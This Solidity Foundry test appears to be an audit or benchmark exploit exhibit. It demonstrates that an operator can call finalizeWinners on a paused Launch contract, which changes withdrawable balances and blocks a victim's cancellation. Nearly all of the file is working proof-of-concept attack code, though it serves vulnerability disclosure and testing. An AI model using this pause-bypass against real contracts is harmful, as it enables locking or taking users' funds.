// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L11b1_r4 is ExhibitHarness {
    bytes32 constant P1 = "cm6o2sldi00003b74facm5z9n"; // testLaunchParticipationId
    bytes32 constant P2 = "cm6o2sldi00003b74facm5z9p";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1); // admin pauses/unpauses around the attack

        _setupLaunchGroup();
        _victim(user1);
        _attacker(operator);
        _protocol(address(launch));

        // Victim holds two participations of 1000 tokens each (2000 currency locked)
        _participate(user1, P1);
        _participate(user1, P2);

        // Probe BEFORE: victim cancels participation P2 (fresh legitimate op, must succeed)
        bytes memory cancelP2 = _cancelCalldata(P2);
        vm.prank(user1);
        bool okBefore = _probe("cancelParticipation", address(launch), cancelP2);
        assertTrue(okBefore, "probe before failed");

        // ---- Attack: state mutated while the contract is paused ----
        vm.prank(admin.addr);
        launch.pause();

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = P1;
        bytes memory finData = abi.encodeCall(Launch.finalizeWinners, (testLaunchGroupId, winners));
        bool ok = _bypass("finalizeWinners while paused", address(launch), finData);
        assertTrue(ok, "finalizeWinners should succeed while paused");

        vm.prank(admin.addr);
        launch.unpause();
        // ---- end attack ----

        // Forbidden effect: fund-relevant state mutated during the pause
        ParticipationInfo memory info = launch.getParticipationInfo(P1);
        assertTrue(info.isFinalized, "participation finalized while paused");
        assertEq(
            launch.getWithdrawableAmountByCurrency(address(currency)),
            1000 * 10 ** launch.tokenDecimals(),
            "withdrawable balance increased while paused"
        );

        // Probe AFTER: victim cancels participation P1 (fresh op of same kind, now blocked)
        bytes memory cancelP1 = _cancelCalldata(P1);
        vm.prank(user1);
        bool okAfter = _probe("cancelParticipation", address(launch), cancelP1);
        assertFalse(okAfter, "victim cancel should be blocked by paused-state finalization");
    }

    function _participate(address who, bytes32 participationId) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: who,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(who);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function _cancelCalldata(bytes32 participationId) private view returns (bytes memory) {
        CancelParticipationRequest memory request = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        return abi.encodeCall(Launch.cancelParticipation, (request, sig));
    }
}
